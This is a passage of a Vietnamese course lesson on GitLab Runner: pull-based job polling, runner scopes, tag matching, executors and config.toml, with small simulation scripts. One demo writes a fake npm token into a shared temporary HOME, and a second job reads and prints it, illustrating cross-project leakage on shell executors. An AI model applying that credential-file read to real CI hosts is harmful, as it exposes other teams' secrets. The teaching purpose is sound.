  <span class="lc-body"><span class="lc-title">Codecov — Security update (2021)</span><span class="lc-sub">The official notice about the script altered to collect CI environment variables.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Bài 6.3 · GitLab Runner</span>
<h2>GitLab không đẩy việc cho máy nào cả: runner tự đến hỏi, và executor quyết định job chạy trong cái hộp nào</h2>
<p class="lead">Bài này trả lời: job trong <code>.gitlab-ci.yml</code> chạy trên máy nào, ai chọn máy đó, và vì sao có job cứ <em>pending</em> (đang chờ) mãi. Học xong bạn đọc được trang Runners của một project, chọn đúng tag, đọc được <code>config.toml</code> và biết executor nào an toàn cho việc gì.</p>

<p>Tình huống tuần đầu thực tập: bạn thêm một job, push, và nó đứng yên ở <em>pending</em> cả buổi sáng. Không có log, không có lỗi đỏ. Mentor chỉ hỏi: "Runner nào được phép nhận job đó?". Bài này giúp bạn trả lời câu ấy.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-13-1-runner-hoat-dong">GitHub Actions 13.1 — Runner làm việc thế nào</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">13.3 — Bảo mật self-hosted</a>: runner (máy nhận việc) tự gọi đi để xin việc nên không cần mở cổng vào; nó chạy bất cứ mã nào job đưa cho; máy giữ lại sau job thì job sau thấy được dấu vết. Bài này chỉ nói chỗ GitLab khác: ba phạm vi runner, cách ghép tag, executor và <code>config.toml</code>.</p></div>

<p>Cần có sẵn: lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (project <code>labflow</code>, runner tag <code>jgc-lab</code>, thư mục <code>jgc-lab</code> đã cài <code>js-yaml</code>), và cách đọc <code>default</code>, <code>image</code> ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">bài 6.2</a>. Node 22 trở lên.</p>

<h3>Liên tưởng: công nhân thời vụ đến bảng phân công</h3>
<p><strong>GitLab</strong> là cái bảng phân công. <strong>Runner</strong> là công nhân thời vụ: chủ động đến bảng hỏi "có phiếu nào hợp tay nghề tôi không". <strong>Tag</strong> (nhãn) là yêu cầu ghi trên phiếu: "cần biết lái xe nâng". <strong>Executor</strong> (cách thực thi) là chỗ người đó làm việc: làm ngay trên bàn chung của xưởng, hay mỗi phiếu được cấp một phòng riêng mới dọn.</p>
<div class="kv-grid">
<div class="kv"><span class="k">GitLab Runner (chương trình nhận việc)</span><span class="v">Một chương trình bạn cài trên một máy. Nó đăng ký với GitLab rồi xin job.</span></div>
<div class="kv"><span class="k">Phạm vi (scope)</span><span class="v">Những project nào được dùng runner này.</span></div>
<div class="kv"><span class="k">Tag (nhãn chọn)</span><span class="v">Job đòi, runner có. Quyết định ai được nhận.</span></div>
<div class="kv"><span class="k">Executor (bộ thực thi)</span><span class="v">Runner chạy job bằng cách nào: shell, Docker, Kubernetes…</span></div>
</div>

<h3>Runner kéo việc về</h3>
<p>GitLab.com không gọi vào laptop của bạn. Runner gọi <strong>đi</strong> (outbound, kết nối từ máy runner ra ngoài) tới GitLab, hỏi xin việc, rồi gửi log và kết quả về. Nhờ vậy runner đặt sau router nhà hay tường lửa công ty vẫn chạy, miễn là nó ra được tới GitLab.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">có pipeline mới</span><span class="lz-d">GitLab tạo các job. Job chưa ai nhận ở trạng thái pending.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">runner hỏi việc</span><span class="lz-d">Runner định kỳ gửi yêu cầu tới GitLab. Khoảng cách do check_interval đặt, mặc định 3 giây.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">GitLab ghép</span><span class="lz-d">Xét phạm vi, tag, protected, tạm dừng. Có job hợp thì giao.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">executor chạy</span><span class="lz-d">Tạo môi trường, lấy mã, chạy before_script và script.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">báo về</span><span class="lz-d">Log được gửi dần trong lúc chạy; cuối cùng là success hoặc failed.</span></div>
</div>
<p>Để thấy mô hình này bằng mắt, chương trình <code>02-keo-viec.mjs</code> dựng một "GitLab" đồ chơi ở <code>127.0.0.1:20420</code> và một "runner" đồ chơi. Chỉ máy chủ mở cổng. Runner chỉ gọi đi, hỏi 100 mili-giây một lần (cho demo ngắn), rồi chạy lệnh bằng <code>sh</code> thật. Đường dẫn <code>/xin-viec</code> là tôi đặt, <em>không phải</em> API của GitLab.</p>
<pre><code class="language-javascript">// Một "GitLab" đồ chơi và một "runner" đồ chơi. Chỉ máy chủ mở cổng; runner chỉ GỌI ĐI.
import http from 'node:http';
import { spawnSync } from 'node:child_process';

console.log('MÔ PHỎNG (không phải GitLab hay GitLab Runner thật) — minh hoạ mô hình runner kéo việc');
const CONG = 20420;
const hangDoi = [];
const may = http.createServer((req, res) =&gt; {
  let than = '';
  req.on('data', (d) =&gt; { than += d; });
  req.on('end', () =&gt; {
    if (req.url === '/xin-viec') {
      const job = hangDoi.shift();
      res.writeHead(job ? 201 : 204);
      return res.end(job ? JSON.stringify(job) : undefined);
    }
    const kq = JSON.parse(than);
    console.log(&#96;  máy chủ  &lt;- &#36;{kq.ten}: &#36;{kq.trangThai}, log "&#36;{kq.log}"&#96;);
    res.end();
  });
});
await new Promise((ok) =&gt; may.listen(CONG, '127.0.0.1', ok));

const goi = (duong, du) =&gt; fetch(&#96;http://127.0.0.1:&#36;{CONG}&#36;{duong}&#96;, { method: 'POST', body: du });
const ngu = (ms) =&gt; new Promise((ok) =&gt; setTimeout(ok, ms));

try {
  setTimeout(() =&gt; hangDoi.push({ ten: 'test', lenh: 'echo hai test dat' }), 250);
  setTimeout(() =&gt; hangDoi.push({ ten: 'smoke', lenh: 'echo khong thay app; exit 7' }), 300);
  let daLam = 0;
  for (let luot = 1; daLam &lt; 2 &amp;&amp; luot &lt;= 20; luot++) {
    const res = await goi('/xin-viec');
    console.log(&#96;runner hỏi lần &#36;{luot} -&gt; &#36;{res.status === 201 ? 'có việc' : 'chưa có việc'}&#96;);
    if (res.status !== 201) { await ngu(100); continue; }
    const job = await res.json();
    const r = spawnSync('sh', ['-c', job.lenh], { encoding: 'utf8' });
    const trangThai = r.status === 0 ? 'success' : &#96;failed (mã thoát &#36;{r.status})&#96;;
    await goi('/ket-qua', JSON.stringify({ ten: job.ten, trangThai, log: r.stdout.trim() }));
    daLam++;
  }
} finally {
  may.close();
}</code></pre>
<p>Chạy bằng <code>node 02-keo-viec.mjs</code>. Output một lần chạy trên máy soạn (macOS arm64, Node 26.8.1); số lần hỏi hụt phụ thuộc thời gian nên máy bạn có thể khác:</p>
<div class="out">MÔ PHỎNG (không phải GitLab hay GitLab Runner thật) — minh hoạ mô hình runner kéo việc
runner hỏi lần 1 -&gt; chưa có việc
runner hỏi lần 2 -&gt; chưa có việc
runner hỏi lần 3 -&gt; chưa có việc
runner hỏi lần 4 -&gt; có việc
  máy chủ  &lt;- test: success, log "hai test dat"
runner hỏi lần 5 -&gt; có việc
  máy chủ  &lt;- smoke: failed (mã thoát 7), log "khong thay app"</div>
<p>Đọc ba điều. Ba lần đầu runner về tay không, đó là chuyện bình thường. Máy chủ không biết runner ở đâu, nó chỉ trả lời khi được hỏi. Và job <code>smoke</code> đỏ chỉ vì lệnh trả mã thoát 7.</p>
<p>So với Jenkins đã học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">bài 1.2</a>: ở Jenkins, controller giữ hàng đợi và <em>phân</em> build cho executor của một agent (kể cả khi agent là bên mở kết nối). Ở GitLab, bạn nghĩ theo chiều ngược: runner còn rảnh thì mới đi xin.</p>

<h3>Ba phạm vi: instance, group, project</h3>
<p>"Shared runner" trong lời nói hằng ngày là <strong>instance runner</strong> (runner cho toàn bộ bản cài GitLab). Trên GitLab.com, loại này gồm các máy do GitLab vận hành.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">instance (dùng chung)</span><span class="lz-v">Mọi project trên bản GitLab đó. Quản trị viên (administrator) tạo.</span></div>
<div class="lz-layer"><span class="lz-k">group (cho một nhóm)</span><span class="lz-v">Mọi project trong group và subgroup. Cần vai trò Owner của group để tạo.</span></div>
<div class="lz-layer"><span class="lz-k">project (cho một project)</span><span class="lz-v">Chỉ project được gắn. Cần vai trò Maintainer để tạo (Settings → CI/CD → Runners).</span></div>
</div>
<p>Càng xuống dưới, càng ít người chạm được vào máy. Máy giữ khoá deploy nên nằm ở tầng hẹp nhất. Một project runner còn có thể gắn thêm cho project khác, trừ khi bạn tích "Lock to current projects" (khoá vào các project hiện tại).</p>
<div class="callout warn"><p><strong>Instance runner có tồn tại chưa chắc project của bạn dùng nó.</strong> Mỗi project bật hoặc tắt riêng: Settings → CI/CD → Runners, công tắc <strong>"Turn on instance runners for this project"</strong> (bật instance runner cho project này). Lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> đã bảo bạn <em>tắt</em> nó, còn runner <code>jgc-lab-mac</code> (tag <code>jgc-lab</code>) thì không tích Run untagged jobs. Vì vậy trong project <code>labflow</code> dựng đúng theo lab, một job không tag như <code>lint</code> sẽ đứng ở pending: không có runner dùng chung nào nhận thay.</p></div>
<p>Khi nhiều job cùng chờ, thứ tự chia khác nhau. Theo tài liệu, instance runner dùng hàng đợi <strong>fair usage</strong> (chia công bằng): ưu tiên project đang có ít job chạy trên instance runner nhất. Group và project runner dùng <strong>FIFO</strong> (first in, first out — vào trước ra trước). Chương trình <code>04-hang-doi.mjs</code> cho dự án A đẩy 5 job trước, rồi B và C mỗi dự án 1 job:</p>
<pre><code class="language-javascript">// Cùng 7 job, 2 chỗ chạy: instance runner (fair usage) và project/group runner (FIFO).
console.log('MÔ PHỎNG (không phải bộ lập lịch GitLab) — quy tắc theo docs.gitlab.com/ci/runners/runners_scope');
console.log('giả định: 2 chỗ chạy, job nào cũng dài 1 nhịp, hoà thì job vào hàng trước đi trước');

const hang = ['A1', 'A2', 'A3', 'A4', 'A5', 'B1', 'C1'];
const duAn = (job) =&gt; job[0];

function xep(kieu) {
  const cho = [...hang];
  let nhip = 0;
  console.log(&#96;== &#36;{kieu}&#96;);
  while (cho.length) {
    const dangChay = [];
    while (dangChay.length &lt; 2 &amp;&amp; cho.length) {
      let i = 0;
      if (kieu === 'fair usage') {
        const dem = (job) =&gt; dangChay.filter((d) =&gt; duAn(d) === duAn(job)).length;
        for (let k = 1; k &lt; cho.length; k++) if (dem(cho[k]) &lt; dem(cho[i])) i = k;
      }
      dangChay.push(...cho.splice(i, 1));
    }
    console.log(&#96;nhịp &#36;{++nhip}: &#36;{dangChay.join(' ')}&#96;);
  }
}

xep('fair usage');
xep('FIFO');</code></pre>
<div class="out">MÔ PHỎNG (không phải bộ lập lịch GitLab) — quy tắc theo docs.gitlab.com/ci/runners/runners_scope
giả định: 2 chỗ chạy, job nào cũng dài 1 nhịp, hoà thì job vào hàng trước đi trước
== fair usage
nhịp 1: A1 B1
nhịp 2: A2 C1
nhịp 3: A3 A4
nhịp 4: A5
== FIFO
nhịp 1: A1 A2
nhịp 2: A3 A4
nhịp 3: A5 B1
nhịp 4: C1</div>
<p>Với fair usage, B và C không phải đứng sau cả năm job của A. Với FIFO, C chờ tới nhịp cuối. <em>Nếu… thì sao</em> cả công ty dùng chung một group runner và một đội đẩy 40 job cùng lúc (ví dụ <code>parallel:matrix</code>, một job nhân ra nhiều biến thể)? Các đội còn lại chờ. Đó là lý do đội lớn thường có runner riêng. Mô phỏng này chỉ giữ hai quy tắc xếp hàng: nó giả định mọi job dài như nhau và hoà thì ai vào trước đi trước.</p>

<h3>Tag chọn runner: phải đủ MỌI tag</h3>
<p>Quy tắc theo tài liệu: runner được chọn khi nó có <strong>tất cả</strong> tag mà job khai. Runner có thừa tag cũng không sao. Job không khai tag chỉ chạy trên runner đã tích <strong>Run untagged jobs</strong> (chạy job không tag). Thêm hai cổng nữa:</p>
<ul>
<li><strong>Protected runner</strong> (runner được bảo vệ): chỉ nhận job của nhánh được bảo vệ (đã gặp ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">bài 6.1</a>) hoặc của <strong>Git tag</strong> (nhãn phiên bản, ví dụ <code>v1.0</code>) được bảo vệ. Git tag này không phải tag của runner đang nói ở đoạn trên. Tài liệu còn cho tuỳ chọn để nó chạy merge request pipeline (pipeline của yêu cầu gộp mã).</li>
<li><strong>Paused</strong> (tạm dừng): không nhận job nào.</li>
</ul>
<p>Hai tệp dưới đây mô tả ba runner giả định và năm job. <code>runners.yml</code> là định dạng tôi tự đặt cho mô phỏng, không phải cấu hình của GitLab:</p>
<pre><code class="language-yaml">- ten: jgc-lab-mac
  pham_vi: project
  tags: [jgc-lab]
  chay_job_khong_tag: false
  protected: false
  paused: false
- ten: nhom-chung
  pham_vi: group
  tags: [linux, docker]
  chay_job_khong_tag: true
  protected: false
  paused: false
- ten: prod-deploy
  pham_vi: project
  tags: [deploy-prod]
  chay_job_khong_tag: false
  protected: true
  paused: false</code></pre>
<pre><code class="language-yaml">test:
  tags: [jgc-lab]
  script: [npm test]
lint:
  script: [npm run lint]
build-anh:
  tags: [linux, docker]
  script: [./ci/build.sh]
huan-luyen:
  tags: [docker, gpu]
  script: [./ci/train.sh]
deploy:
  tags: [deploy-prod]
  script: [./ci/deploy.sh]</code></pre>
<p>Chương trình <code>01-ghep-runner.mjs</code> đọc hai tệp đó rồi nói job nào được ai nhận, và nếu không ai nhận thì vì sao:</p>
<pre><code class="language-javascript">// Job nào được runner nào nhận? Dùng: node 01-ghep-runner.mjs viec.yml runners.yml
import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (tep) =&gt; yaml.load(fs.readFileSync(tep, 'utf8'));
const [tepViec = 'viec.yml', tepRunner = 'runners.yml'] = process.argv.slice(2);
const viec = doc(tepViec);
const runners = doc(tepRunner);
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/runners/configure_runners');
console.log(&#96;khoá cấp cao của &#36;{tepViec}: &#36;{Object.keys(viec).join(', ')}&#96;);
const danhRieng = ['stages', 'default', 'variables', 'include', 'workflow'];
const jobs = Object.entries(viec).filter(([k]) =&gt; !danhRieng.includes(k) &amp;&amp; !k.startsWith('.'));

// Trả về '' nếu runner nhận được, ngược lại trả về lý do bị loại
function lyDoLoai(runner, tags, nhanhBaoVe) {
  if (runner.paused) return 'đang tạm dừng';
  if (runner.protected &amp;&amp; !nhanhBaoVe) return 'runner protected, nhánh không được bảo vệ';
  if (tags.length === 0) return runner.chay_job_khong_tag ? '' : 'không chạy job không tag';
  const thieu = tags.filter((t) =&gt; !runner.tags.includes(t));
  return thieu.length ? &#96;thiếu tag &#36;{thieu.join(',')}&#96; : '';
}

for (const [nhanh, baoVe] of [['feature/dat-phong', false], ['main', true]]) {
  console.log(&#96;== pipeline trên &#36;{nhanh} (&#36;{baoVe ? 'được bảo vệ' : 'không bảo vệ'})&#96;);
  for (const [ten, job] of jobs) {
    const tags = job.tags ?? viec.default?.tags ?? [];
    const kq = runners.map((r) =&gt; [r.ten, lyDoLoai(r, tags, baoVe)]);
    const nhan = kq.filter(([, lyDo]) =&gt; !lyDo).map(([r]) =&gt; r);
    console.log(&#96;&#36;{ten.padEnd(11)} [&#36;{tags}] → &#36;{nhan.length ? nhan.join(', ') : 'PENDING, không runner nào nhận'}&#96;);
    if (!nhan.length) for (const [r, lyDo] of kq) console.log(&#96;    &#36;{r}: &#36;{lyDo}&#96;);
  }
}</code></pre>
<pre><code class="language-bash">node 01-ghep-runner.mjs viec.yml runners.yml</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/runners/configure_runners
khoá cấp cao của viec.yml: test, lint, build-anh, huan-luyen, deploy
== pipeline trên feature/dat-phong (không bảo vệ)
test        [jgc-lab] → jgc-lab-mac
lint        [] → nhom-chung
build-anh   [linux,docker] → nhom-chung
huan-luyen  [docker,gpu] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag docker,gpu
    nhom-chung: thiếu tag gpu
    prod-deploy: runner protected, nhánh không được bảo vệ
deploy      [deploy-prod] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag deploy-prod
    nhom-chung: thiếu tag deploy-prod
    prod-deploy: runner protected, nhánh không được bảo vệ
== pipeline trên main (được bảo vệ)
test        [jgc-lab] → jgc-lab-mac
lint        [] → nhom-chung
build-anh   [linux,docker] → nhom-chung
huan-luyen  [docker,gpu] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag docker,gpu
    nhom-chung: thiếu tag gpu
    prod-deploy: thiếu tag docker,gpu
deploy      [deploy-prod] → prod-deploy</div>
<p>Bốn bài học từ output:</p>
<ul>
<li><code>lint</code> không có tag nên rơi vào <code>nhom-chung</code>, runner duy nhất chịu nhận job trần. Bạn <em>không chọn</em> máy, và không biết trước nó có gì.</li>
<li><code>huan-luyen</code> đòi <code>docker</code> và <code>gpu</code>. <code>nhom-chung</code> có <code>docker</code> nhưng thiếu <code>gpu</code>: vẫn bị loại.</li>
<li><code>deploy</code> pending trên nhánh <code>feature/dat-phong</code>, chạy được trên <code>main</code>. Đó là runner protected làm đúng việc.</li>
<li>Job pending không phải job đỏ. Không có log để đọc, nên phải đi xem cấu hình.</li>
</ul>
<p>Mô phỏng bỏ qua: phạm vi runner, số chỗ còn trống, khoá runner vào project và tuỳ chọn cho merge request pipeline.</p>
<p>Khác Jenkins: label của Jenkins viết được biểu thức, ví dụ <code>linux &amp;&amp; !gpu</code> hoặc <code>mac || linux</code>. Danh sách <code>tags</code> của GitLab chỉ có nghĩa "VÀ".</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Pending? 1</span><span class="lz-t">có runner online không</span><span class="lz-d">Mở Settings → CI/CD → Runners. Định dùng runner dùng chung thì xem công tắc "Turn on instance runners for this project" đã bật chưa.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">tag của job</span><span class="lz-d">Nhớ cả tag thừa hưởng từ default. Runner phải có đủ.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">job không tag?</span><span class="lz-d">Cần một runner project này dùng được và có tích Run untagged jobs. Lab 0.1: instance runner tắt, runner jgc-lab-mac (tag jgc-lab) không nhận, nên pending.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">protected, paused</span><span class="lz-d">Nhánh của bạn có được bảo vệ không; runner có bị tạm dừng không.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">còn chỗ không</span><span class="lz-d">concurrent và limit có thể đang đầy.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — gỡ tag cho job hết pending.</strong> Gỡ tag thì job chạy thật, nhưng trên bất kỳ runner nào nhận job trần, có thể là một máy không có Docker, hoặc máy của đội khác. Job deploy mà mất tag có thể chạy ở máy không được phép giữ bí mật. Cách tránh: tìm đúng lý do bị loại, sửa tag của job hoặc của runner, và hỏi người quản runner trước khi đổi.</p></div>

<h3>Executor: cùng một job, bốn kiểu hộp</h3>
<p>Khi đăng ký runner, bạn chọn executor. Nó quyết định <code>script</code> chạy ở đâu và job sau thấy gì của job trước.</p>
<table>
<thead><tr><th>Executor</th><th>Job chạy ở đâu</th><th>image: có tác dụng?</th><th>Dấu vết giữa các job</th><th>Hợp khi</th></tr></thead>
<tbody>
<tr><td>shell</td><td>Thẳng trên máy cài runner, bằng người dùng của runner</td><td>Không</td><td>Dễ còn lại</td><td>Máy riêng cho một việc đặc biệt, chỉ chạy mã tin được</td></tr>
<tr><td>docker</td><td>Mỗi job một container riêng</td><td>Có</td><td>Hệ tệp container mới; volume thì giữ</td><td>Lựa chọn thường gặp cho CI web</td></tr>
<tr><td>kubernetes</td><td>Mỗi job một pod trong cụm</td><td>Có</td><td>Pod mới</td><td>Công ty đã có cụm và nhiều job</td></tr>
<tr><td>docker-autoscaler / instance</td><td>Máy được tạo thêm theo nhu cầu</td><td>Tuỳ loại</td><td>Tuỳ cấu hình</td><td>Tải lên xuống mạnh (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-2-co-gian">bài 10.2</a>)</td></tr>
</tbody>
</table>
<p>Một điều ít hướng dẫn cũ nhắc: theo trang Executors hiện tại, <strong>shell</strong> (cùng SSH, VirtualBox, Parallels, Custom) đang ở <em>maintenance mode</em> (chế độ bảo trì, chỉ còn sửa lỗi bảo mật), còn Docker Machine đã <em>deprecated</em> (lỗi thời). Nhóm được khuyên dùng gồm Kubernetes, Docker, Docker Autoscaler và Instance. Bạn vẫn sẽ gặp shell runner ở dự án cũ.</p>

<h3>Executor shell: bàn làm việc chung</h3>
<p>Shell executor chạy lệnh ngay trên máy. Muốn <code>npm</code> thì phải cài Node lên máy đó trước. Mọi job dùng chung một người dùng hệ điều hành, nên chung thư mục nhà, chung các công cụ đã đăng nhập. Tài liệu viết thẳng: chạy job bằng shell executor nói chung là không an toàn.</p>
<p>Chương trình <code>03-sach-ban.mjs</code> cho thấy hậu quả bằng bash thật. Job của dự án A ghi một token <em>giả</em> vào <code>~/.npmrc</code> (tệp cấu hình npm). Rồi job của dự án B thử đọc:</p>
<pre><code class="language-javascript">// Hai job chạy trên CÙNG một thư mục nhà (kiểu shell) và trên thư mục nhà MỚI mỗi job.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';

console.log('MÔ PHỎNG (không phải GitLab Runner; không có container) — bash thật, thư mục tạm');
const goc = fs.mkdtempSync(path.join(process.cwd(), 'tam-'));
const jobA = 'echo "//registry.example/:_authToken=GIA-CHI-DE-THU" &gt; "$HOME/.npmrc"';
const jobB = 'if [ -f "$HOME/.npmrc" ]; then echo "doc duoc: $(cat "$HOME/.npmrc")"; else echo "khong co .npmrc"; fi';

function chay(lenh, nha) {
  fs.mkdirSync(nha, { recursive: true });
  const r = spawnSync('bash', ['-euo', 'pipefail', '-c', lenh],
    { encoding: 'utf8', env: { PATH: process.env.PATH, HOME: nha } });
  return (r.stdout + r.stderr).trim();
}

try {
  console.log('== kiểu shell: hai dự án chung một người dùng, một HOME');
  chay(jobA, path.join(goc, 'may-chung'));
  console.log(&#96;job của dự án B: &#36;{chay(jobB, path.join(goc, 'may-chung'))}&#96;);

  console.log('== kiểu dùng một lần: mỗi job một HOME mới, xong thì xoá');
  chay(jobA, path.join(goc, 'job-1'));
  fs.rmSync(path.join(goc, 'job-1'), { recursive: true });
  console.log(&#96;job của dự án B: &#36;{chay(jobB, path.join(goc, 'job-2'))}&#96;);
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab Runner; không có container) — bash thật, thư mục tạm
== kiểu shell: hai dự án chung một người dùng, một HOME
job của dự án B: doc duoc: //registry.example/:_authToken=GIA-CHI-DE-THU
== kiểu dùng một lần: mỗi job một HOME mới, xong thì xoá
job của dự án B: khong co .npmrc</div>
<p>Cùng một đoạn lệnh, chỉ khác chỗ chạy. Mô phỏng này không dựng container; nó chỉ mô phỏng ý "mỗi job một thư mục nhà mới".</p>

<h3>Executor docker: mỗi job một container</h3>
<p>Với Docker executor, runner tạo container từ <code>image</code> của job. Bên cạnh còn có <strong>helper container</strong> (container phụ, do runner dùng để lấy mã, xử lý cache và artifact). Nếu job khai <code>services</code> (dịch vụ đi kèm, ví dụ PostgreSQL để test), mỗi service là thêm một container (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">bài 7.5</a>).</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Chuẩn bị</div><div class="lz-nsub">Kéo ảnh theo pull_policy, bật services.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Helper: lấy mã</div><div class="lz-nsub">Tải repo, khôi phục cache và artifact.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Container từ image của job</div><div class="lz-nsub">Chạy before_script, script, rồi after_script.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Helper: gửi kết quả</div><div class="lz-nsub">Lưu cache, tải artifact lên. Container của job bị bỏ.</div></div></div>
</div>
<p>Cấu hình của runner nằm trong <code>config.toml</code> (TOML là kiểu tệp cấu hình <code>khoá = giá trị</code>). Đây là một tệp mẫu để đọc; token là chữ giả. Máy soạn đã đọc lại tệp này bằng thư viện <code>tomllib</code> của Python để chắc cú pháp đúng:</p>
<pre><code class="language-text">concurrent = 2        # cả máy: tối đa 2 job cùng lúc
check_interval = 3    # giây, giữa hai lần hỏi việc (mặc định 3)

[[runners]]
  name = "jgc-lab-mac"
  url = "https://gitlab.com/"
  token = "TOKEN_GIA_CHI_DE_MINH_HOA"
  executor = "docker"
  limit = 1           # riêng runner này: 1 job (0 = không giới hạn)
  [runners.docker]
    image = "node:22"
    privileged = false
    pull_policy = ["always"]
    volumes = ["/cache"]
    allowed_images = ["node:*", "alpine:*"]</code></pre>
<p>Script <code>06-toml.py</code> dưới đây đọc tệp mẫu (lưu thành <code>config-mau.toml</code> cùng thư mục) rồi tự in tên các khoá. Hai dòng output là do chính script in ra, không phải thông báo của GitLab Runner:</p>
<pre><code class="language-python"># đọc config-mau.toml rồi in tên các khoá (cần Python 3.11 trở lên)
import tomllib

with open("config-mau.toml", "rb") as f:
    cfg = tomllib.load(f)

print("khoa cap cao:", ", ".join(cfg))
print("runners[0].docker:", ", ".join(cfg["runners"][0]["docker"]))</code></pre>
<div class="out">khoa cap cao: concurrent, check_interval, runners
runners[0].docker: image, privileged, pull_policy, volumes, allowed_images</div>
<table>
<thead><tr><th>Khoá</th><th>Nghĩa</th><th>Nhớ gì</th></tr></thead>
<tbody>
<tr><td><code>concurrent</code></td><td>Số job tối đa cùng lúc của <em>cả</em> tiến trình runner (mọi mục <code>[[runners]]</code>)</td><td>Giống số executor, nhưng đặt ở máy runner</td></tr>
<tr><td><code>limit</code></td><td>Trần riêng cho một mục runner</td><td>0 (mặc định) là không giới hạn riêng</td></tr>
<tr><td><code>check_interval</code></td><td>Số giây giữa các lần hỏi việc</td><td>Mặc định 3</td></tr>
<tr><td><code>pull_policy</code></td><td><code>always</code>, <code>if-not-present</code> (chỉ kéo khi máy chưa có), <code>never</code></td><td>Mặc định <code>always</code></td></tr>
<tr><td><code>privileged</code></td><td>Container được đặc quyền gần như máy chủ</td><td>Để <code>false</code>; chuyện build ảnh ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-1-registry">bài 8.1</a></td></tr>
<tr><td><code>volumes</code></td><td>Thư mục gắn vào container của job</td><td>Giữ lại giữa các lần build</td></tr>
<tr><td><code>allowed_images</code></td><td>Danh sách mẫu ảnh job được phép dùng</td><td>Rào chắn cho runner nhiều người dùng</td></tr>
</tbody>
</table>
<p>Nếu tệp của bạn ghi <code>check_interval = 0</code>, đừng hiểu là "hỏi liên tục": theo tài liệu, giá trị từ 0 trở xuống nghĩa là dùng mặc định.</p>
<p><strong>Container mới không có nghĩa là mọi thứ đều mới.</strong> Thư mục khai trong <code>volumes</code> (ví dụ <code>/cache</code>) sống qua nhiều job, và thư mục mã của project cũng có thể được dùng lại giữa các lượt chạy. Thứ chắc chắn mới là phần hệ tệp riêng của container, ví dụ một tệp bạn ghi vào <code>/tmp</code>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — đặt <code>pull_policy = "if-not-present"</code> cho runner dùng chung để job nhanh hơn.</strong> Tài liệu bảo mật cảnh báo: một người không có quyền kéo một ảnh riêng tư vẫn dùng được bản đã nằm sẵn trên máy do job của người khác kéo về. Cách tránh: runner nhiều người dùng để <code>always</code> (hoặc <code>never</code> với bộ ảnh được dọn sẵn có kiểm soát).</p></div>

<h3>Executor kubernetes: mỗi job một pod</h3>
<p><strong>Kubernetes</strong> (hệ thống điều phối container trên nhiều máy) có đơn vị nhỏ nhất là <strong>pod</strong> (một nhóm container chạy cùng nhau). Runner dùng executor này không tự chạy job: nó xin cụm tạo một pod cho mỗi job, trong đó có container <code>build</code> (ảnh của job), container <code>helper</code>, và một container cho mỗi service. Xong job thì dọn pod.</p>
<pre><code class="language-text">[[runners]]
  executor = "kubernetes"
  [runners.kubernetes]
    namespace = "gitlab-runner"
    image = "node:22"</code></pre>
<p>(Đoạn này không chạy trong bài — máy soạn không có cụm và không có GitLab Runner.) Namespace là ngăn tên chia tài nguyên trong cụm. Runner cần được cấp quyền (RBAC — phân quyền theo vai trò) để tạo và xoá pod. Phần cụm sẽ học kỹ ở khoá <a href="/courses/kubernetes">Kubernetes</a>; agent trên cụm phía Jenkins đã gặp ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">bài 3.2</a>.</p>

<h3>Runner của GitLab.com và runner tự host</h3>
<p><strong>Hosted runner</strong> là instance runner do GitLab chạy cho GitLab.com. <strong>Self-managed / tự host</strong> là runner bạn cài và tự chăm. Số liệu dưới đây đọc từ docs.gitlab.com ngày 08/12/2026; hãy mở lại trang trước khi dựa vào nó:</p>
<table>
<thead><tr><th></th><th>Hosted trên GitLab.com</th><th>Tự host</th></tr></thead>
<tbody>
<tr><td>Máy của job</td><td>Mỗi job một máy ảo riêng, xoá sau khi chạy</td><td>Tuỳ bạn cấu hình</td></tr>
